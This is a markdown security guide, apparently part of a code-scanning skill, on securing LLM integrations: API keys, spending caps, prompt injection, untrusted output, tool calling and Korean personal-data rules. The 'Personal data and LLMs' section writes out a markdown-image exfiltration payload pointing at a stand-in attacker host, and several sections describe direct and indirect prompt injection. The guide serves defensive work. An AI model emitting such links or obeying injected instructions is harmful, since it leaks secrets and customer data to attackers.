# AI / LLM Integration Security

## API Keys Are Server-Side Only

AI API keys (OpenAI, Anthropic, Google, etc.) must never appear in client-side code. They allow unlimited API usage at your expense. A leaked key can drain thousands of dollars in minutes.

- No `NEXT_PUBLIC_OPENAI_API_KEY`
- No API keys in React Native / Expo bundles
- No API keys in client-side JavaScript

All AI API calls go through your backend. The client sends the user's message to your server; your server calls the AI API.

## Spending Caps

Set hard spending caps on every AI API provider:
- OpenAI: Usage limits in dashboard
- Anthropic: Spending limits in console
- Google: Budget alerts in Cloud Console

Also implement **per-user usage limits** in your application:
- Track token usage per user in your database
- Set daily/monthly caps per user or per tier
- Return a clear error when limits are exceeded
- Don't rely on the AI provider's caps alone — they may have lag

Tier (barunson-security-scan): an LLM endpoint that anyone can call with **no login and no
per-user or per-IP limit** is 🛑 운영 불가: a stranger can spend the account's money today, and
if the prompt carries customer data the same call also leaks it overseas. With a login but no
limit (and open sign-up): 🔶 심각. With login and limits but no provider spending cap: 🔷.

## Prompt Injection

User input must be sanitized before inclusion in prompts. Never concatenate raw user input into system prompts:

```typescript
// BAD: user can override system instructions
const prompt = `You are a helpful assistant. User says: ${userInput}`;

// BETTER: separate system and user messages
const messages = [
  { role: 'system', content: 'You are a helpful assistant.' },
  { role: 'user', content: userInput },
];
```

Even with separate messages, be aware that sophisticated prompt injection can still occur. For high-stakes applications, consider:
- Input validation and filtering
- Output validation before acting on LLM responses
- Limiting the LLM's capabilities (no tool access for user-facing chat)

## LLM Output Is Untrusted

LLM responses should be treated as untrusted user input:

- **Sanitize before rendering as HTML** — LLM output can contain script tags or event handlers
- **Never execute LLM output as code** without sandboxing
- **Validate tool/function call parameters** — if using function calling, validate all returned parameters against an allowlist and schema before executing

## Tool / Function Calling

If your application gives an LLM access to tools (database queries, API calls, file operations):
- Restrict operations to a safe allowlist
- Validate all parameters from the LLM against a schema
- Use least-privilege access (read-only where possible)
- Log all tool invocations for audit
- Never let the LLM construct raw SQL or shell commands from user input

## Personal data and LLMs (added for the barunson-security-scan skill)

(Not part of the original vibe-security text.)

- **Customer data in prompts is a transfer to the provider**, usually overseas: 국외 이전 under
  개인정보 보호법 제28조의8 and a 처리위탁 to disclose. Send only what the feature needs; never
  주민등록번호, accounts, card data or health data. Strip or pseudonymise names and phone numbers
  when the task does not need them. See `personal-data.md`.
- **Logging prompts** (LangSmith, Helicone, Langfuse, provider dashboards, your own DB) stores the
  personal data inside them: same rules as any log.
- **Data exfiltration through rendered output**: if LLM output is rendered as Markdown/HTML,
  an injected instruction can make it emit `![](https://attacker/?q=<secret or customer data>)`
  and the browser sends the data when it loads the image. Disallow remote images and links in
  rendered LLM output, or allowlist hosts.
- **Indirect prompt injection**: documents, web pages, e-mails or customer messages the model
  reads can carry instructions. A model that reads untrusted content must not also hold tools
  that read other customers' data or send messages without confirmation.
- **RAG over customer data**: retrieval must filter by the caller (user/tenant) before the model
  sees anything. A shared vector index queried without an owner filter returns other customers'
  documents: High.
- **Excessive agency**: tools exposed to a user-facing model (database queries, refunds, SMS,
  file access) need server-side authorization of the *user*, not of the model, plus limits.
- **Training opt-out**: check that the provider account or API settings do not allow customer
  data to be used for training, and say "needs owner confirmation" if it cannot be seen.

## Scanner leads for LLM use (added in 3.0)

- `llm-call`: every place the code calls an LLM, through an SDK (Anthropic, OpenAI, Google,
  Vercel AI SDK, LangChain, Bedrock) or by plain HTTP to the provider's API host. Each is an
  entry-point question: is a login required, and is there a per-user limit? An LLM endpoint
  with neither is 🛑 under the paid-API rule.
- `pii-to-llm`: a file that calls an LLM and also reads phone, e-mail, address, memo, birth
  date or account fields. Check whether those fields reach the prompt. If they do, customer
  data is sent to a third party, usually abroad: see "Personal data and LLMs" above and
  `personal-data.md` (국외 이전).
- `llm-browser-key`: `dangerouslyAllowBrowser: true`. The SDK is running in the browser, so
  the API key is in every visitor's hands: 🛑, same as any server secret in client code.
- `context.files_calling_llm` in `scan.json` gives the count for the coverage table.

When the model can call tools, run an agent loop, or the project provides or configures MCP
servers, continue in `mcp-and-agents.md`.
